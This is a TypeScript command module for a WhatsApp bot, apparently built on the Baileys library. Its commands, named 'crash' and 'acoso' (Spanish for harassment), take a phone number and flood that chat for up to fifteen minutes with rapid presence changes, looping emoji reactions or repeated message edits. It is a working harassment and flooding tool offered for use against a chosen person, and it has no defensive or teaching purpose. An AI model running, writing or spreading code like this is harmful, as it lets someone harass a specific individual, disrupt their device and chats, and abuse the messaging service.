export const command = ['crash', 'acoso'];
export const category = 'tools';
export const description = 'Satura un chat con presencia, reacciones y ediciones.';
export const owner = true;
export const needsGroupMetadata = false;

const VIVOS = new Map<string, boolean>();

export default async function (sock: any, msg: any, extra: any) {
    const jid: string = (extra.args[0] || '').replace(/[^\d]/g, '') + '@s.whatsapp.net';
    const modo = (extra.args[1] || 'presence').toLowerCase();
    const seg = Math.min(Number(extra.args[2]) || 120, 900);

    if (extra.args[0] === 'stop') {
        for (const k of VIVOS.keys()) VIVOS.set(k, false);
        return msg.reply('🛑 todo detenido');
    }
    if (!extra.args[0]) return msg.reply('Uso: `.crash <número> <presence|react|edit|call> [seg]`');

    const fin = Date.now() + seg * 1000;
    VIVOS.set(jid + modo, true);
    const enviado = await sock.sendMessage(msg.from, { text: `💥 *${modo}* sobre ${jid} · ${seg}s` }, { quoted: msg });

    await sock.presenceSubscribe(jid).catch(() => {});
    let n = 0;

    if (modo === 'presence') {
        while (Date.now() < fin && VIVOS.get(jid + modo)) {
            const estado = n % 3 === 0 ? 'recording' : n % 3 === 1 ? 'composing' : 'paused';
            await sock.sendPresenceUpdate(estado, jid).catch(() => {});
            n++;
            await new Promise((r) => setTimeout(r, 120));
        }
    } else if (modo === 'react') {
        const base = await sock.sendMessage(jid, { text: '💥' });
        const emojis = ['🔥', '💥', '⚡', '🫠', '😵', '🎯', '💀'];
        while (Date.now() < fin && VIVOS.get(jid + modo)) {
            await sock.sendMessage(jid, { react: { text: emojis[n % emojis.length], key: base.key } }).catch(() => {});
            n++;
            await new Promise((r) => setTimeout(r, 250));
        }
    } else if (modo === 'edit') {
        const base = await sock.sendMessage(jid, { text: 'x' });
        while (Date.now() < fin && VIVOS.get(jid + modo)) {
            await sock.sendMessage(jid, { text: `x${n}`.repeat(4), edit: base.key }).catch(() => {});
            n++;
            await new Promise((r) => setTimeout(r, 300));
        }
    }

    await sock.sendMessage(msg.from, { text: `🏁 fin · ${n} stanzas`, edit: enviado.key }).catch(() => {});
}
